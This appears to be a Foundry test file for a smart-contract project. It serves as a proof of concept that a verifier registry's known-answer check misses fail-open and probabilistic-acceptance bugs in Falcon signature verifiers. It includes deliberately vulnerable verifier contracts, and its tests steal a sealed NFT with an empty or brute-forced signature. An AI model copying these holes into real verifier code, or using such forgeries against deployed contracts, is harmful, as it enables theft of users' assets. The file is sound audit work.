// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {console2} from "forge-std/console2.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";

/// Stand-in for a Falcon adapter with a fail-open error path: the result starts as "true" (as in
/// assembly that presets result = 1 and clears it on a mismatch) and a malformed-input check exits
/// early without clearing it. For well-formed 40-byte signatures it behaves exactly like the
/// project's mock Falcon verifier, so it answers the stored known-answer test correctly.
contract FailOpenVerifier is IPQVerifier {
    bytes32 public immutable domain = keccak256(bytes("falcon"));

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool ok)
    {
        ok = true;
        if (signature.length < 40) return ok; // BUG: malformed input leaves result = 1
        bytes memory expected =
            abi.encodePacked(keccak256(abi.encodePacked(domain, publicKey, message)), bytes8(0x5151515151515151));
        ok = keccak256(signature) == keccak256(expected);
    }
}

/// Stand-in for an adapter whose norm check sometimes passes for random s1 (e.g. an accumulator
/// that wraps): correct signatures verify, and about 1 in 64 random well-formed blobs also verify.
contract LossyVerifier is IPQVerifier {
    bytes32 public immutable domain = keccak256(bytes("falcon"));

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        bytes memory expected =
            abi.encodePacked(keccak256(abi.encodePacked(domain, publicKey, message)), bytes8(0x5151515151515151));
        if (keccak256(signature) == keccak256(expected)) return true;
        if (signature.length != 40) return false;
        return uint256(keccak256(abi.encodePacked(publicKey, message, signature))) % 64 == 0;
    }
}

contract KatMissesFailOpenBugClassesPoC is Base {
    Seal council;
    bytes councilPk = bytes("council falcon");
    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        council = _sealFor(councilPk, bytes("council backup"));
        registry.setGovernor(address(council));
    }

    /// The governor (a Seal) proposes `next` with the stored Falcon KAT, waits 30 days, activates.
    function _install(address next) internal {
        VerifierRegistry.KnownAnswer memory none;
        _exec(
            council, councilPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (1, next, none))), 0
        );
        vm.warp(vm.getBlockTimestamp() + 30 days);
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), next, "buggy verifier is live");
    }

    function _sealedBoyForAlice() internal returns (Seal s) {
        s = _aliceSeal();
        _mint(address(s), 1); // Boy #1 minted straight into alice's Seal
        assertTrue(boys.isSealed(1));
        assertEq(boys.ownerOf(1), address(s));
    }

    function _theftCalls(Seal s) internal view returns (Seal.Call[] memory) {
        return _call(address(boys), 0, abi.encodeCall(IERC721.transferFrom, (address(s), attacker, 1)));
    }

    /// (i) Fail-open error path: passes propose and activate, then an EMPTY signature moves the Boy.
    function test_kat_missesFailOpenErrorPath_theft() public {
        Seal s = _sealedBoyForAlice();
        _install(address(new FailOpenVerifier()));

        // alicePk is public: it is in the calldata of createSeal and every execute.
        Seal.Call[] memory calls = _theftCalls(s);
        vm.prank(attacker);
        s.execute(calls, type(uint256).max, 0, alicePk, "");

        assertEq(boys.ownerOf(1), attacker, "sealed Boy moved without a Falcon signature");
        assertFalse(boys.isSealed(1));
    }

    /// (ii) Probabilistic acceptance (p = 1/64): the KAT's two forgery samples miss it; an attacker
    /// grinds signatures off-chain until one verifies, then takes the Boy.
    function test_kat_missesProbabilisticForgery_theft() public {
        Seal s = _sealedBoyForAlice();
        LossyVerifier lossy = new LossyVerifier();
        _install(address(lossy));

        Seal.Call[] memory calls = _theftCalls(s);
        uint256 deadline = type(uint256).max;
        bytes memory digest = abi.encodePacked(s.executeDigest(calls, deadline, 0, s.nonce()));

        bytes memory forged;
        uint256 tries;
        for (tries = 1; tries <= 10_000; ++tries) {
            bytes memory candidate = abi.encodePacked(keccak256(abi.encode("salt", tries)), bytes8(uint64(tries)));
            if (lossy.verify(alicePk, digest, candidate)) {
                forged = candidate;
                break;
            }
        }
        console2.log("forgery found after tries:", tries);
        assertEq(forged.length, 40);

        vm.prank(attacker);
        s.execute(calls, deadline, 0, alicePk, forged);
        assertEq(boys.ownerOf(1), attacker, "sealed Boy moved with a ground forgery");
    }
}
